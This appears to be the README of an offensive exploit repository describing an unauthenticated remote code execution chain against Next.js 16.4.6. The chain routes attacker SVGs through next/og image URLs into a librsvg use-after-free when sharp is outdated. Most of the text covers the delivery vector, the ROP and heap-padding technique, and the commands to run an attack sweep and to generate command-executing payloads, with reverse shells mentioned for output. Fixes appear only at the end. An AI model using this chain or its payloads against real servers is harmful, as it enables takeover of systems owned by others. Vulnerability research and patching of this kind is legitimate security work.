# nextstrike-og — RCE on Next.js 16.4.6 through next/og

The follow-up kill to `nextstrike`: an **unauthenticated remote code execution
chain that works against Next.js 16.4.6**, the current fully-patched LTS line
(every public Next.js RCE is fixed there), when the deployment's `sharp` is
below 0.35.5.

## Why this still works on 16.4.6

Vercel closed the known doors to CVE-2026-96889 (the librsvg use-after-free,
RUSTSEC-2026-0305):

- `/_next/image` no longer hands SVGs to sharp: they are rejected unless
  `dangerouslyAllowSVG`, and even then they are served **unoptimized**
  (`BYPASS_TYPES`), never rasterized. The `<!--ftypavif-->` sniffing bypass
  (GHSA-7qx7-33qx-rqx2) was closed in 16.4.5 by validating the AVIF/HEIC
  ftyp box size — the smallest XML-prefixed fake box is ~1 GB, above the
  50 MB `maximumResponseBody` default.
- `next/og` text and attribute injection (CVE-2026-94545) was closed in
  16.3.6: satori now escapes attacker-controlled values in SVG content,
  attributes, and styles.

**The door left open:** an attacker-controlled *image URL* inside
`ImageResponse`. Satori fetches the image, keeps SVG bytes verbatim as a
data URI, and embeds them as a nested `<image>` in the rendered SVG. On the
Node runtime with `sharp` installed, that SVG is rasterized by
libvips → librsvg → libxml2, with **no sniffing, no `dangerouslyAllowSVG`,
no `BYPASS_TYPES`**. Nested SVG images are fully parsed: XInclude and DTD
entities are processed inside them (verified end-to-end on 16.4.6 over
HTTP — a nested XIncluded rect renders).

So an OG route that renders a request-supplied logo/avatar URL — a very
common pattern — hands raw attacker SVG to the same native parser chain that
CVE-2026-96889 lives in. With `sharp < 0.35.5` (an application-level
dependency that `next` does not pin; stale lockfiles keep it), the
use-after-free is reachable again on a fully patched Next.js.

## The chain

1. `GET/POST /og?img=<data:image/svg+xml;base64,...>` (or an attacker-hosted
   SVG URL) on a Next.js 16.4.6 app with `runtime = 'nodejs'` and
   `sharp@0.35.4`.
2. The payload SVG (built with the public harness from
   [lion9453/CVE-2026-96889-nextjs-rce](https://github.com/lion9453/CVE-2026-96889-nextjs-rce))
   carries an entity whose expansion triggers an `<xi:include>` of a document
   that re-declares the same entity — the duplicate frees the `xmlEntity`
   libxml2 is still using, and a ROP chain encoded as IEEE-754 doubles inside
   a `<path>` hijacks control. Non-PIE official node builds need no address
   leak; the gadget table is extracted per node build with
   `harness/find-gadgets.py`.
3. `execve` runs the attacker's command (≤ 71 bytes) as the server process.
   Output is out-of-band (marker file / reverse shell).

## Verified in this lab

| Step | Result |
| --- | --- |
| Nested SVG + XInclude + DTD entities rendered through `/og` on 16.4.6 | ✅ (pixel-verified over HTTP) |
| Instrumented `@vercel/og` render: payload bytes reach sharp verbatim | ✅ (captured the exact SVG librsvg received) |
| Full RCE over HTTP through the stock `/og` route (pad 23171, fresh worker) | ✅ confirmed once (`touch /tmp/next1646-pwned` ran; HTTP 200) |
| Same delivery shape in a standalone harness (og wasm + font state loaded) | ✅ 12/12 across fresh processes |
| Same payload on `sharp@0.35.6` (librsvg 2.63.2) | ✅ renders clean (patched) |

The shot is heap-layout sensitive (the librsvg UAF lands only when the freed
144-byte `xmlEntity` chunk is reused by attacker-controlled bytes): each
worker layout and command spelling wants its own `--pad`. Fresh small
processes hit reliably with the default table; a long-lived `next start`
worker needs a pad sweep, and misses render clean rather than crash, so the
sweep is quiet. `fire.py` implements that sweep; the public harness's model
is the same — retune `--pad`, retry after worker restarts.

## Run it

```sh
npm install            # next 16.4.6, react 19.3.1, sharp 0.35.4
npx next build
npx next start -p 3400

# deterministic in-process probe (heap-state dependent; see README)
curl -s http://127.0.0.1:3400/selftest; ls /tmp/next1646-pwned

# realistic attack sweep
python3 fire.py http://127.0.0.1:3400
```

To generate more payloads for another node build:

```sh
git clone https://github.com/lion9453/CVE-2026-96889-nextjs-rce
cd CVE-2026-96889-nextjs-rce
python3 -I harness/find-gadgets.py --node $(which node) --version vX.Y.Z --out g.json
node exploit.mjs --rce --write pwn-padN.svg --command 'touch /tmp/next1646-pwned' --gadgets g.json --pad N
```

## Root cause and credit

- The memory bug: librsvg use-after-free on duplicated entities across nested
  XInclude (RUSTSEC-2026-0305 / CVE-2026-96889), fixed in librsvg 2.63.2 and
  shipped in `sharp >= 0.35.5`. **Upgrade sharp** to close it.
- The delivery vector on patched Next.js lines (attacker image URLs in
  `next/og` reaching librsvg verbatim) was found and verified end-to-end in
  this repository's lab; the payload engineering and gadget extraction come
  from the public PoC above (lion9453), building on EQSTLab/CVE-2026-94545.
- Fix for your app, in order of strength: upgrade `sharp` to ≥ 0.35.5;
  don't pass request-controlled image URLs into `ImageResponse`; render OG
  routes on the edge runtime (resvg-wasm sandbox, no native librsvg).

Authorized testing only. Point it at things you own.
